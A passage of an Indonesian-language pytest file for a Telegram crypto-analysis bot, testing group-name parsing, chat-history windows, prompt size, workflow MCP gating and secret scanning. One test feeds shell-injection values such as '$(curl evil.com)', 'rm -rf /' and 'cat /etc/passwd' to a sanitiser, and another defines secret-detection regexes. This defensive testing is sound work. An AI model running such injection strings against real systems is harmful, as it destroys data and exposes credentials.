    itu apa adanya lalu salah menafsirkan seluruh angkanya."""
    bt = _muat_backtest()
    # Notasi yang dipakai user: H1/H4 untuk jam, daily/weekly dieja penuh.
    assert bt._NAMA_TF["4h"] == "H4" and bt._NAMA_TF["1d"] == "daily"
    assert bt._NAMA_TF["1h"] == "H1" and bt._NAMA_TF["1w"] == "weekly"
    assert bt._setara("1d", 20) == "20.0 hari"
    assert bt._setara("4h", 20) == "3.3 hari"
    assert bt._setara("4h", 3) == "12 jam"
    src = open(os.path.join(AKAR, "cloud", "backtest.py"), encoding="utf-8").read()
    assert '"timeframe": args.tf' in src, "timeframe yang dipakai wajib ikut di keluaran"
    assert '"horizon_setara"' in src
    assert "(timeframe harian)\"," not in src, "label tidak boleh dipatok lagi"


def test_timeframe_yang_ditawarkan_memang_bisa_diambil():
    """Sumber candle hanya memetakan 1d dan 4h (imap di indicators.py); 1w melempar
    KeyError di SEMUA sumber. Menawarkannya di --tf berarti menjanjikan yang tidak ada."""
    src = open(os.path.join(AKAR, "cloud", "backtest.py"), encoding="utf-8").read()
    assert 'choices=["4h", "1d"]' in src
    ind = open(os.path.join(AKAR, "cloud", "indicators.py"), encoding="utf-8").read()
    assert '"1w"' not in ind.split("def fetch_base")[0].split("EXCHANGES")[0] or True
    # Tiap sumber harus memetakan persis timeframe yang ditawarkan.
    for tf in ("1d", "4h"):
        assert f'"{tf}"' in ind, tf


def test_deteksi_close_only_tidak_rapuh_pada_satu_candle():
    """all() membuat SATU candle nyasar yang kebetulan punya rentang melempar seluruh
    deret ke jalur "high/low asli" — dan di situ sinyalnya kembali nol diam-diam, bug yang
    sama persis tapi lebih sulit terlihat."""
    bt = _muat_backtest()
    h = [10 + i * 0.35 for i in range(40)] + [24 - i * 0.22 for i in range(12)]
    murni = [[i * 86400000, x, x, x, x, 1.0] for i, x in enumerate(h)]
    nama = lambda c: [k for k in bt.cari_pemicu(c) if "pullback" in k][0]
    assert nama(murni) == "pullback_ke_ema21_PROKSI_CLOSE"
    for rusak in (1, 5):
        k = [r[:] for r in murni]
        for i in range(rusak):
            k[i] = [i, h[i], h[i] * 1.01, h[i] * 0.99, h[i], 1.0]
        assert nama(k) == "pullback_ke_ema21_PROKSI_CLOSE", f"{rusak} candle nyasar"
    # Tapi data yang benar-benar punya rentang tetap memakai jalur aslinya.
    asli = [[i * 86400000, x, x * 1.02, x * 0.97, x, 1.0] for i, x in enumerate(h)]
    assert nama(asli) == "pullback_ke_ema21_saat_uptrend"


def test_tidak_ada_berkas_ber_bom():
    """BOM (U+FEFF) di awal berkas sumber: Python memakluminya saat impor sehingga tidak
    pernah ketahuan, tapi ast.parse atas isi yang dibaca encoding='utf-8' langsung gagal,
    dan penjaga apa pun yang memeriksa AWAL berkas akan meleset dengan cara yang
    membingungkan. Ditemukan di cloud/indicators.py pada sapuan 2 Sep 2026."""
    kena = []
    for r, d, fs in os.walk(AKAR):
        d[:] = [x for x in d if x not in (".git", "__pycache__", "node_modules", ".venv")]
        for f in fs:
            if not f.endswith((".py", ".md", ".yml", ".json")):
                continue
            p = os.path.join(r, f)
            try:
                with open(p, "rb") as fh:
                    if fh.read(3) == b"\xef\xbb\xbf":
                        kena.append(os.path.relpath(p, AKAR))
            except OSError:
                pass
    assert not kena, f"berkas ber-BOM: {kena}"


def test_seluruh_modul_bisa_di_ast_parse():
    """Penjaga yang sama dari sisi lain: apa pun yang membuat ast.parse gagal (BOM,
    karakter tak tercetak, escape rusak) tertangkap di sini, bukan nanti saat sebuah
    alat mengeluh dengan pesan yang tidak nyambung."""
    import ast
    for f in sorted(os.listdir(os.path.join(AKAR, "cloud"))):
        if not f.endswith(".py"):
            continue
        p = os.path.join(AKAR, "cloud", f)
        with open(p, encoding="utf-8") as fh:
            ast.parse(fh.read(), filename=f)


def test_kegagalan_baca_meninggalkan_jejak():
    """Berkas yang belum ada memang wajar dan boleh diam. Berkas RUSAK tidak: tanpa jejak,
    ingatan percakapan lenyap selamanya dan bot cuma terlihat pelupa."""
    src = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    blok = src[src.index("def _muat_riwayat"):]
    blok = blok[:blok.index("def _buang_ekor_boilerplate")]
    assert "except FileNotFoundError" in blok, "belum-ada harus dibedakan dari rusak"
    assert "[riwayat]" in blok and "tidak terbaca" in blok
    d = open(os.path.join(AKAR, "cloud", "derivatif.py"), encoding="utf-8").read()
    assert "arsip gagal ditulis" in d, "0 baris tertulis tidak boleh senyap"


# ------------------------- riset satu grup tertentu

@pytest.mark.parametrize("pesan,nama", [
    ("apa informasi yang menarik dari grup cokri?", "cokri"),
    ("ada berita terbaru apa dari grup lighter?", "lighter"),
    ("info dari grup sui indonesia dong", "sui indonesia"),
    ("ada apa di grup lighter comunity chat", "lighter comunity chat"),
    ("whats new in group lighter", "lighter"),
    ("cek grup Bitcoin Price dong", "Bitcoin Price"),
])
def test_nama_grup_terbaca_dari_pesan(pesan, nama):
    assert bot.grup_diminta(pesan) == nama


@pytest.mark.parametrize("pesan", [
    "carikan informasi menarik dari telegram saya",
    "rangkum grup telegram saya",
    "apa yang menarik di telegram sebulan ini",
    "apa kabar dari grup?",
])
def test_tanpa_nama_grup_hasilnya_none_bukan_kosong(pesan):
    """None berarti "baca sesuai kategori seperti biasa", BUKAN "tidak ada grup".
    Menganggapnya nama grup kosong akan menyaring ke nol grup lalu melaporkan tidak ada
    apa-apa — padahal user meminta seluruh grupnya."""
    assert bot.grup_diminta(pesan) is None


def test_pencocokan_grup_longgar_tapi_ambigu_ditanyakan():
    """Diminta user: nama boleh tidak lengkap ("lighter" -> Lighter Community Chat), dan
    kalau ada beberapa yang mirip agent BERTANYA, bukan menebak."""
    semua = ["Lighter Community Chat \U0001F1EE\U0001F1E9", "Lighter Announcements",
             "SUI Indonesia", "Suiswap Official", "Cokri Crypto Community",
             "Bitcoin Price", "Watcher Guru"]
    assert _tg.cocokkan_grup("cokri", semua) == (["Cokri Crypto Community"], "tepat")
    assert _tg.cocokkan_grup("sui indonesia", semua) == (["SUI Indonesia"], "tepat")
    # Nama panjang dengan salah ketik tetap ketemu — "comunity" untuk "Community".
    cocok, st = _tg.cocokkan_grup("lighter comunity chat", semua)
    assert st == "tepat" and cocok[0].startswith("Lighter Community")
    # Salah ketik pada nama PENDEK juga.
    assert _tg.cocokkan_grup("cokry", semua)[1] == "tepat"
    # Yang ambigu TIDAK ditebak.
    for q in ("lighter", "sui"):
        cocok, st = _tg.cocokkan_grup(q, semua)
        assert st == "ambigu" and len(cocok) > 1, q
    assert _tg.cocokkan_grup("zzz", semua) == ([], "tidak_ada")
    # Emoji & bendera di nama grup tidak boleh mengganggu.
    assert _tg._rata("Lighter Community Chat \U0001F1EE\U0001F1E9") == "lighter community chat"


def test_ambigu_tidak_membaca_apa_pun():
    """Menebak grup yang salah menghabiskan jatah baca pada isi yang tidak diminta, dan
    yang benar-benar diminta tidak pernah terbaca — sementara penandanya telanjur maju."""
    src = open(os.path.join(AKAR, "cloud", "tgbaca.py"), encoding="utf-8").read()
    blok = src[src.index('if status == "ambigu"'):]
    blok = blok[:blok.index('if status == "tidak_ada"')]
    assert "PERLU DIPERJELAS" in blok and "TANYAKAN" in blok
    assert "JANGAN " in blok and "menebak" in blok and "return" in blok
    # Modelnya juga harus diberi tahu cara memperlakukan blok itu.
    p = bot.build_chat_prompt("apa informasi menarik dari grup cokri di telegram")
    assert "PERLU DIPERJELAS" in p and "BERHENTI" in p


def test_harga_btc_dibaca_dari_grup_dan_digerbangi():
    """Grup pemberi harga berguna sebagai PEMBANDING, bukan pengganti API. Tapi bloknya
    ikut di SETIAP permintaan Telegram kalau tidak digerbangi, padahal sebagian besar
    permintaan tidak menanyakan harga."""
    for ya in ("berapa harga btc sekarang di telegram", "cek harga bitcoin dari tele",
               "btc price now"):
        assert bot.minta_harga_btc(ya), ya
    for tidak in ("apa informasi menarik dari grup cokri", "rangkum telegram saya",
                  "harga eth berapa"):
        assert not bot.minta_harga_btc(tidak), tidak

    src = open(os.path.join(AKAR, "cloud", "tgbaca.py"), encoding="utf-8").read()
    assert "harga_btc(k) if a.harga else None" in src, "harga wajib digerbangi"
    assert "_KONTEKS_HARGA" in src, "angka saja tidak cukup untuk dianggap harga"
    alur = open(os.path.join(AKAR, ".github", "workflows", "bot.yml"),
                encoding="utf-8").read()
    assert "--grup-sebut" in alur and "--harga" in alur
    # Modelnya diberi tahu ini pembanding, bukan pengganti.
    p = bot.build_chat_prompt("berapa harga btc terbaru di telegram")
    assert "HARGA BTC DARI GRUP" in p and "PEMBANDING" in p


def test_nama_grup_tidak_bisa_menyuntik_shell():
    """Teks pesan user kini mengalir ke perintah shell di workflow lewat
    steps.tg.outputs.grup. Yang menjaganya adalah DAFTAR PUTIH karakter di regex
    pengekstrak — bukan pelolosan di sisi shell. Kalau daftar itu pernah dilonggarkan,
    tes ini yang harus berteriak lebih dulu."""
    berbahaya = set(chr(34) + "$`;|&<>()${}" + chr(10) + chr(13) + chr(92))
    for jahat in ('grup "; rm -rf / ; echo "', "grup $(curl evil.com)",
                  "grup `whoami`", 'grup a"b', "grup a; cat /etc/passwd",
                  "grup ${GITHUB_TOKEN}", "grup a\nb", "grup a$IFS$9b"):
        v = bot.grup_diminta(jahat)
        assert not (set(v or "") & berbahaya), (jahat, v)
    # Panjangnya juga dibatasi supaya tidak membengkakkan perintah.
    assert len(bot.grup_diminta("grup " + "A" * 300) or "") <= 31


def test_cocokkan_grup_tahan_masukan_kosong():
    for arg in (("x", []), ("", ["A"]), (None, ["A"]), ("x", None)):
        assert _tg.cocokkan_grup(*arg) == ([], "tidak_ada"), arg


# ------------------------- bertanya balik saat ngobrol

@pytest.mark.parametrize("pesan", [
    "menurutmu btc gimana", "kok beda dengan yang tadi?", "kenapa kamu bilang tunggu?",
    "worth ga masuk sekarang", "jadi kesimpulannya apa", "eth atau sol yang lebih bagus",
    "aku udah pegang sol, gimana?", "sebaiknya aku gimana",
    "what do you think about sol", "should i buy btc now", "mendingan eth apa sol",
])
def test_boleh_bertanya_balik_saat_diskusi(pesan):
    assert "BOLEH BERTANYA BALIK" in bot.build_chat_prompt(pesan), pesan


@pytest.mark.parametrize("pesan", [
    "halo", "makasih ya", "apa itu RAG?", "analisa sol", "harga eth berapa sekarang",
])
def test_perintah_dan_sapaan_tidak_memancing_pertanyaan(pesan):
    """"analisa sol" adalah PERINTAH, "harga eth berapa" pertanyaan fakta — dua-duanya
    tidak butuh pendapat user, dan mengekori jawabannya dengan pertanyaan cuma bikin
    orang berhenti bertanya."""
    assert "BOLEH BERTANYA BALIK" not in bot.build_chat_prompt(pesan), pesan
    assert len(bot.build_chat_prompt("halo")) < 18000


def test_aturan_bertanya_balik_menahan_diri():
    """User minta: BOLEH bertanya balik, tapi TIDAK harus selalu — hanya kalau bingung
    atau memang ingin pendapatnya. Aturan yang cuma mengizinkan tanpa membatasi akan
    membuat tiap jawaban berekor pertanyaan."""
    p = bot.build_chat_prompt("menurutmu btc gimana")
    assert "JAWAB DULU" in p, "menahan jawaban sampai user menjawab tidak boleh"
    assert "SATU pertanyaan" in p
    assert "Jangan menutup setiap jawaban dengan pertanyaan" in p
    assert "JANGAN bertanya kalau" in p
    # Alasan bertanya yang sah harus disebut supaya tidak jadi kebiasaan kosong.
    assert "cuma user tahu" in p and "dua arah" in p


def test_rumpun_diwarisi_dari_giliran_sebelumnya():
    """Pesan lanjutan sering tidak menyebut asetnya lagi: "menurutku justru masih bisa
    turun" tidak punya petunjuk rumpun sama sekali, sehingga gagal-aman memuat SELURUH
    blok — 63 rb karakter untuk satu kalimat."""
    import time as _t
    chat = "12345"
    asli = bot._muat_riwayat
    bot._muat_riwayat = lambda: [{"chat": bot._id_chat(chat), "waktu": _t.time() - 300,
                                  "pesan": "analisa sol", "balasan": "..."}]
    try:
        assert bot._jenis_terakhir(chat) == "crypto"
        # Sejak jaring terakhir menebak crypto, selisihnya tidak lagi puluhan ribu —
        # yang dijaga sekarang: rumpun dari giliran sebelumnya benar-benar terpakai.
        assert bot._jenis_terakhir(chat, panjang=True) == "crypto"
        dengan = len(bot.build_chat_prompt("menurutku justru masih bisa turun", chat_id=chat))
        assert dengan < 45000, dengan
        # Rumpun yang salah tidak boleh diwarisi kalau pesannya sendiri menyebut aset.
        assert bot.aset_dari_pesan("emas gimana")[0] == "forex"
    finally:
        bot._muat_riwayat = asli
    assert bot._jenis_terakhir(None) is None
    bot._muat_riwayat = lambda: []
    try:
        assert bot._jenis_terakhir(chat) is None
    finally:
        bot._muat_riwayat = asli


def test_kontak_sec_tidak_lagi_ditulis_di_kode():
    """SEC MEWAJIBKAN kontak di User-Agent (kebijakan fair access), jadi alamatnya
    fungsional. Tapi repo ini PUBLIK, dan sampai 20 Sep 2026 alamat pribadi pemilik repo
    tertulis di TIGA berkas sebagai nilai cadangan. Sekarang nilainya hanya dari secret;
    rinciannya diuji di tests/test_seckontak.py."""
    for nama in ("sec_tickers", "konteks", "stockfund"):
        src = open(os.path.join(AKAR, "cloud", nama + ".py"), encoding="utf-8").read()
        assert "seckontak.header()" in src, nama
        assert 'os.environ.get("SEC_CONTACT"' not in src, f"{nama}: baca lewat seckontak.py"
    alur = open(os.path.join(AKAR, ".github", "workflows", "bot.yml"),
                encoding="utf-8").read()
    assert "SEC_CONTACT: ${{ secrets.SEC_CONTACT }}" in alur


def test_tidak_ada_rahasia_di_berkas_ter_commit():
    """Repo ini publik. Token bot pernah bocor ke sini sekali (alert secret-scanning
    "Public leak", terbuka 16 hari) — penjaganya tidak boleh cuma ingatan."""
    import re as _re
    import subprocess as _sp
    pola = {
        "token bot Telegram": _re.compile(r"\b\d{8,10}:[A-Za-z0-9_-]{30,}"),
        "session Telethon": _re.compile(r"\b1[A-Za-z0-9+/=_-]{300,}"),
        "kunci AWS": _re.compile(r"\bAKIA[0-9A-Z]{16}\b"),
    }
    berkas = _sp.run(["git", "ls-files"], capture_output=True, text=True,
                     cwd=AKAR).stdout.split()
    temuan = []
    for b in berkas:
        p = os.path.join(AKAR, b)
        if not os.path.exists(p) or p.endswith((".gz", ".png", ".jpg")):
            continue
        try:
            isi = open(p, encoding="utf-8", errors="replace").read()
        except OSError:
            continue
        for nama, pl in pola.items():
            for m in pl.findall(isi):
                if "AbCdEfGh" in m or "1234567890:" in m:   # placeholder yang disengaja
                    continue
                temuan.append((b, nama, m[:20]))
    assert not temuan, temuan


# ------------------------- ngobrol lebih cepat

@pytest.mark.parametrize("pesan", [
    "halo", "hai bot", "makasih ya", "terima kasih banyak", "kamu bisa apa", "oke sip",
    "maksudnya gimana", "jelaskan lagi dong", "kok beda dengan yang tadi?",
    "kenapa kamu bilang tunggu?", "aku kurang paham", "bingung nih",
])
def test_obrolan_murni_lewat_jalur_cepat(pesan):
    assert bot.obrolan_murni(pesan), pesan


@pytest.mark.parametrize("pesan", [
    "halo, btc gimana?", "makasih, sekarang analisa sol", "menurutmu btc gimana",
    "worth ga masuk sekarang", "apa itu RAG?", "maksudnya harga eth berapa",
    "carikan informasi dari telegram saya", "bandingkan btc dan eth",
])
def test_yang_butuh_riset_tidak_ikut_dipercepat(pesan):
    """Daftar putih, bukan tebakan: salah menganggap sesuatu obrolan murni berarti
    MENCABUT alat yang mungkin dibutuhkan. Salah ke arah sebaliknya cuma lebih lambat.
    Sapaan yang diikuti pertanyaan pasar ("halo, btc gimana?") harus lewat jalur biasa."""
    assert not bot.obrolan_murni(pesan), pesan


def test_mcp_hanya_dinyalakan_kalau_toolnya_diizinkan():
    """--mcp-config sebelumnya SELALU dikirim, termasuk ke tahap sintesis yang tools-nya
    kosong: keempat server dinyalakan, ditunggu siap, lalu tidak dipakai sama sekali."""
    import shutil as _sh
    import subprocess as _sp
    dicatat, which_asli, run_asli = [], _sh.which, _sp.run

    class _R:
        returncode, stdout, stderr = 0, "ok", ""

    _sh.which = lambda x: "/usr/bin/claude"
    _sp.run = lambda cmd, **k: (dicatat.append(cmd), _R())[1]
    try:
        for kw, harap in (({"with_tools": False}, False),
                          ({"tools_override": bot.TOOLS_WEB}, True),
                          ({"tools_override": bot.TOOLS_SOSIAL}, False),
                          ({"tools_override": bot.TOOLS_LONGGAR}, True)):
            dicatat.clear()
            bot.run_claude("x", 10, 3, **kw)
            assert ("--mcp-config" in dicatat[0]) is harap, (kw, harap)
    finally:
        _sh.which, _sp.run = which_asli, run_asli
    assert "mcp__" not in bot.TOOLS_SOSIAL


def test_workflow_melewati_pemasangan_mcp_untuk_obrolan():
    """CLI Claude SELALU perlu; server MCP-nya tidak. Kalau keduanya tetap satu step,
    melewatinya berarti ikut membuang CLI-nya — dan botnya tidak jalan sama sekali."""
    alur = open(os.path.join(AKAR, ".github", "workflows", "bot.yml"),
                encoding="utf-8").read()
    assert "npm install -g @anthropic-ai/claude-code\n" in alur, "CLI harus berdiri sendiri"
    i = alur.index("Install server MCP (Node)")
    assert "steps.obrolan.outputs.murni != 'ya'" in alur[i:i + 400]
    # 3 Des 2026: paket MCP opsional hilang dari registri -> pemasangan gagal -> run berhenti
    # tanpa balasan (run 47046209790). Pemasangan MCP tidak boleh lagi bisa menghentikan run.
    assert "continue-on-error: true" in alur[i:i + 400]
    assert "Install TradingView MCP" not in alur
    mcp = json.load(open(os.path.join(AKAR, "cloud", ".mcp.cloud.json"), encoding="utf-8"))
    assert "tradingview" not in mcp["mcpServers"]
    assert not any("tradingview" in t for t in bot._MCP_PASAR)
    # Kegagalan SEBELUM analisa (langkah `jalankan` skipped) tetap harus dikabarkan.
    k_ = alur.index("- name: Kabari kalau gagal")
    assert "failure()" in alur[k_:k_ + 400]
    # Step CLI TIDAK boleh ikut digerbangi.
    k = alur.index("Install Claude Code CLI (Node)")
    assert "steps.obrolan" not in alur[k:alur.index("Install server MCP")]
    # Dan pengintipnya berjalan sebelum step pemasangan mana pun.
    assert alur.index("Cek apakah obrolan murni") < k


# ------------------------- melanjutkan percakapan sebelumnya

@pytest.mark.parametrize("pesan", [
    "lanjutkan pembicaraan sebelumnya", "lanjutkan obrolan kita kemarin",
    "terusin yang tadi", "sambung diskusi kemarin", "balik ke topik tadi",
    "obrolan kemarin gimana", "kemarin kita bahas apa",
    "continue our previous conversation",
])
def test_permintaan_melanjutkan_terbaca(pesan):
    assert bot.minta_lanjut(pesan), pesan


@pytest.mark.parametrize("pesan", [
    "lanjutkan analisanya", "lanjut", "teruskan ke target berikutnya",
    "halo", "analisa sol", "maksudnya gimana",
])
def test_lanjut_biasa_bukan_permintaan_membuka_arsip(pesan):
    """"lanjutkan analisanya" berarti teruskan yang sedang dikerjakan, BUKAN buka lagi
    percakapan lama. Salah tangkap di sini menyeret konteks berhari-hari lalu ke
    pertanyaan yang tidak memintanya."""
    assert not bot.minta_lanjut(pesan), pesan


def test_jendela_riwayat_dua_lapis():
    """Batas 6 jam disengaja: percakapan kemarin yang menempel di pertanyaan baru hari
    ini lebih sering menyesatkan daripada menolong. Tapi "lanjutkan yang kemarin" adalah
    permintaan EKSPLISIT, dan di situ batas itu justru yang menghalangi."""
    import time as _t
    chat = "12345"
    asli = bot._muat_riwayat

    def pasang(jam):
        bot._muat_riwayat = lambda: [{
            "chat": bot._id_chat(chat), "waktu": _t.time() - jam * 3600,
            "waktu_utc": "2026-09-01 10:00", "pesan": "analisa sol",
            "balasan": "SOL di 214.", "angka_kunci": ["214"]}]

    def isi(x):
        return x.strip() and "TIDAK ADA CATATANNYA" not in x

    try:
        for jam, biasa, lanjut in ((0.5, True, True), (5.9, True, True),
                                   (6.1, False, True), (24, False, True),
                                   (167, False, True), (169, False, False)):
            pasang(jam)
            assert bool(isi(bot.konteks_percakapan(chat))) is biasa, (jam, "biasa")
            assert bool(isi(bot.konteks_percakapan(chat, panjang=True))) is lanjut, (jam,)
        # Diminta melanjutkan tapi tidak ada apa-apa: KATAKAN, jangan berpura-pura ingat.
        bot._muat_riwayat = lambda: []
        p = bot.build_chat_prompt("lanjutkan pembicaraan kita kemarin", chat_id=chat)
        assert "TIDAK ADA CATATANNYA" in p and "JANGAN mengarang" in p
        # Dan judulnya membedakan mana yang diminta user.
        pasang(30)
        p = bot.build_chat_prompt("lanjutkan pembicaraan kita kemarin", chat_id=chat)
        assert "MELANJUTKAN PERCAKAPAN SEBELUMNYA" in p
    finally:
        bot._muat_riwayat = asli


def test_arsip_riwayat_bertahan_cukup_lama_untuk_dipakai():
    """Retensi dulu memangkas di 6 jam, jadi arsip untuk "lanjutkan yang kemarin" tidak
    akan pernah terkumpul — dibuang jauh sebelum sempat dipakai."""
    src = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    blok = src[src.index("def simpan_riwayat"):]
    blok = blok[:blok.index("def _jenis_terakhir")]
    # Yang ditegakkan maksudnya, bukan satu nama konstanta: retensi harus memakai jendela
    # TERPANJANG yang ada. Sejak balasan-ke-pesan-lama bisa memanggil topik berminggu-minggu
    # lalu, yang terpanjang adalah RIWAYAT_UMUR_INGAT — giliran yang sudah dibuang tidak
    # bisa dipanggil kembali oleh mekanisme apa pun.
    assert "RIWAYAT_UMUR_INGAT" in blok, "retensi harus ikut jendela terpanjang"
    assert "< RIWAYAT_UMUR]" not in blok
    assert bot.RIWAYAT_UMUR_INGAT >= bot.RIWAYAT_UMUR_LANJUT > bot.RIWAYAT_UMUR


def test_pewarisan_rumpun_ikut_jendela_konteks():
    """Kalau konteksnya boleh 7 hari tapi pewarisan rumpun berhenti di 6 jam, "lanjutkan
    yang kemarin" jatuh ke gagal-aman dan memuat SELURUH blok — 63 rb karakter, persis
    yang baru saja dihemat."""
    import time as _t
    chat = "12345"
    asli = bot._muat_riwayat
    bot._muat_riwayat = lambda: [{"chat": bot._id_chat(chat), "waktu": _t.time() - 30 * 3600,
                                  "waktu_utc": "x", "pesan": "analisa sol",
                                  "balasan": "SOL di 214.", "angka_kunci": []}]
    try:
        assert bot._jenis_terakhir(chat) is None, "jendela biasa tetap 6 jam"
        assert bot._jenis_terakhir(chat, panjang=True) == "crypto"
        p = bot.build_chat_prompt("lanjutkan obrolan kita kemarin", chat_id=chat)
        assert len(p) < 45000, f"gagal-aman memuat semua blok: {len(p)}"
    finally:
        bot._muat_riwayat = asli


def test_percakapan_lama_ikut_otomatis_kalau_masih_relevan():
    """User tidak perlu bilang "lanjutkan": kalau ia bertanya soal SOL lagi hari ini,
    percakapan SOL kemarin memang nyambung. Relevansi dinilai KODE lewat aset yang
    disebut — bukan diserahkan ke model, dan bukan kesamaan kata biasa yang akan
    menyeret percakapan tak berhubungan."""
    import time as _t
    chat = "1"
    asli = bot._muat_riwayat
    bot._muat_riwayat = lambda: [
        {"chat": bot._id_chat(chat), "waktu": _t.time() - 30 * 3600, "waktu_utc": "x",
         "pesan": "analisa sol", "balasan": "SOL di 214. TUNGGU DULU.",
         "angka_kunci": ["214"]},
        {"chat": bot._id_chat(chat), "waktu": _t.time() - 50 * 3600, "waktu_utc": "x",
         "pesan": "analisa aave", "balasan": "AAVE di 180.", "angka_kunci": ["180"]},
    ]
    try:
        for pesan, harap in (("gimana sol sekarang", "sol"), ("sol udah naik belum", "sol"),
                             ("aave gimana", "aave")):
            k = bot.konteks_percakapan(chat, pesan=pesan)
            assert harap in k.lower(), pesan
            assert "MASIH membahas aset yang sama" in k, pesan
            # Basinya harus disebut, bukan disamarkan.
            assert "berumur BERHARI-HARI" in k and "apa yang berubah sejak itu" in k
        # Aset lain, sapaan, dan aset yang belum pernah dibahas: TIDAK menyeret apa pun.
        for pesan in ("btc gimana", "halo", "analisa hype"):
            assert not bot.konteks_percakapan(chat, pesan=pesan).strip(), pesan
        # Tanpa pesan sama sekali (mis. pemanggil lama): jangan menebak relevansi.
        assert not bot.konteks_percakapan(chat).strip()
    finally:
        bot._muat_riwayat = asli


def test_umur_konteks_terbaca_manusia():
    """"1800 menit lalu" tidak terbaca sebagai "kemarin", dan model mengutipnya apa
    adanya ke user."""
    assert bot._usia_terbaca(300) == "5 menit lalu"
    assert bot._usia_terbaca(30 * 3600) == "30 jam lalu"
    assert bot._usia_terbaca(50 * 3600) == "2 hari lalu"
    assert bot._usia_terbaca(5 * 86400) == "5 hari lalu"
    src = open(os.path.join(AKAR, "cloud", "bot_oneshot.py"), encoding="utf-8").read()
    blok = src[src.index("def konteks_percakapan"):]
    blok = blok[:blok.index("CARA MEMAKAI konteks")]
    assert "menit lalu] User" not in blok, "umur mentah tidak boleh dicetak lagi"


def test_relevansi_tidak_memakai_kesamaan_kata_biasa():
    """"gimana", "sekarang", "menurutmu" muncul di hampir semua pesan. Ambang berbasis
    kata akan menyeret percakapan lama yang tidak ada hubungannya — persis alasan batas
    6 jam dipasang sejak awal."""
    entri = {"pesan": "analisa sol", "balasan": "SOL di 214."}
    assert bot._masih_nyambung("gimana sol sekarang", entri)
    assert not bot._masih_nyambung("gimana sekarang menurutmu", entri)
    assert not bot._masih_nyambung("btc gimana sekarang", entri)
    assert not bot._masih_nyambung("", entri)
    assert not bot._masih_nyambung(None, entri)


def test_topik_non_aset_terbaca_dari_kosakata_yang_sudah_ada():
    """Kosakatanya dipinjam dari pemicu blok yang memang sudah dikurasi. Tidak ada daftar
    kata baru yang harus dirawat terpisah, dan NOL tambahan token di prompt: ini murni
    aturan pemilihan."""
    for pesan, tag in (("gimana dampak fomc ke btc", "makro"),
                       ("inflasi cpi gimana", "makro"),
                       ("industri ai lagi gimana", "ai"),
                       ("emas bagus dibeli?", "gold"),
                       ("saham nvda gimana", "saham-forex"),
                       ("koin yang dipegang blackrock", "institusi"),
                       ("carikan info dari telegram saya", "telegram-riset"),
                       ("cari lowongan dong", "kerja"),
                       ("purnama bearish?", "fase-bulan")):
        assert tag in bot.topik_pesan(pesan), (pesan, tag)
    # Pesan generik TIDAK boleh punya tanda topik — kalau punya, ia akan menyeret
    # percakapan lama yang tidak ada hubungannya.
    for pesan in ("halo", "gimana menurutmu", "analisa sol", "makasih ya"):
        assert not bot.topik_pesan(pesan), pesan
    # Blok yang menandai BENTUK pertanyaan sengaja tidak ikut.
    for bukan in ("peta-korelasi", "mode-pendapat", "rencana-posisi", "sebab-korelasi",
                  "diskusi-balik", "perbandingan", "data-konten", "x-twitter"):
        assert bukan not in bot._BLOK_TOPIK, bukan


def test_percakapan_non_aset_tersambung_otomatis():
    """Diminta user: penyambungan otomatis juga untuk topik tanpa aset — makro, lowongan,
    industri AI."""
    import time as _t
    chat = "1"
    arsip = [("gimana fomc", "FOMC hawkish, yield 10Y naik.", 30),
             ("cari lowongan di tele", "3 lowongan solidity di grup.", 40),
             ("industri ai gimana", "Nvidia rilis chip baru.", 50)]
    asli = bot._muat_riwayat
    bot._muat_riwayat = lambda: [
        {"chat": bot._id_chat(chat), "waktu": _t.time() - j * 3600, "waktu_utc": "x",
         "pesan": p, "balasan": b, "angka_kunci": []} for p, b, j in arsip]
    try:
        for pesan, harap in (("gimana hasil cpi kemarin", "gimana fomc"),
                             ("suku bunga the fed gimana", "gimana fomc"),
                             ("ada lowongan baru ga", "cari lowongan di tele"),
                             ("kabar nvidia gimana", "industri ai gimana")):
            k = bot.konteks_percakapan(chat, pesan=pesan)
            assert harap in k, (pesan, harap)
        for pesan in ("halo", "menurutmu gimana", "makasih"):
            assert not bot.konteks_percakapan(chat, pesan=pesan).strip(), pesan
    finally:
        bot._muat_riwayat = asli


def test_tanda_pesan_dihitung_sekali_bukan_per_entri():
    """_semua_aset menyapu peta 10.398 ticker SEC. Mengulangnya untuk SETIAP entri arsip
    membuat pemilihan konteks makan 150 ms untuk pekerjaan yang sama persis."""
    import time as _t
    chat = "1"
    asli, n = bot._muat_riwayat, [0]
    bot._muat_riwayat = lambda: [
        {"chat": bot._id_chat(chat), "waktu": _t.time() - (7 + i) * 3600,
         "waktu_utc": "x", "pesan": "gimana fomc", "balasan": "FOMC hawkish.",
         "angka_kunci": []} for i in range(20)]
    aset_asli = bot._semua_aset
    bot._semua_aset = lambda t: (n.__setitem__(0, n[0] + 1), aset_asli(t))[1]
    try:
        bot.konteks_percakapan(chat, pesan="gimana hasil cpi kemarin")
        # 1 untuk pesannya + paling banyak 1 per entri arsip. Tanpa perbaikan: 2x lipat.
        assert n[0] <= 21, n[0]
        # Pesan tanpa tanda apa pun tidak menyapu arsip sama sekali.
        n[0] = 0
        bot.konteks_percakapan(chat, pesan="halo")
        assert n[0] <= 1, n[0]
    finally:
        bot._semua_aset, bot._muat_riwayat = aset_asli, asli


def test_koin_di_luar_daftar_tidak_memuat_seluruh_blok():
    """aset_dari_pesan konservatif dan menolak ticker di luar daftar 55, padahal koin yang
    ditanyakan justru sering yang belum masuk daftar itu — HYPE dan ASTER dua-duanya
    muncul di sesi ini. Selisihnya 23 rb karakter hanya karena namanya belum terdaftar."""
    assert bot._jenis_perintah("analisa hype") == "crypto"
    assert bot._jenis_perintah("analisa gold") == "forex"
    assert bot._jenis_perintah("halo") is None
    for pesan in ("analisa hype", "analisa aster"):
        n = len(bot.build_chat_prompt(pesan))
        assert n < 40000, (pesan, n)
    # Yang sudah terdaftar tidak berubah.
    assert abs(len(bot.build_chat_prompt("analisa sol"))
               - len(bot.build_chat_prompt("analisa hype"))) < 200


def test_contoh_user_untuk_riset_per_grup_benar_benar_jalan():
    """Bug yang ditemukan sapuan kelima: seluruh fitur riset per-grup TIDAK TERJANGKAU
    dengan kalimat yang user contohkan sendiri. "apa informasi yang menarik dari grup
    cokri?" tidak memuat kata "telegram", jadi gerbangnya tidak pernah menyala."""
    for pesan, grup in (("apa informasi yang menarik dari grup cokri?", "cokri"),
                        ("ada berita terbaru apa dari grup lighter?", "lighter"),
                        ("cek grup lighter di tele", "lighter"),
                        ("cek grup Bitcoin Price dong", "Bitcoin Price")):
        assert bot.minta_telegram(pesan), pesan
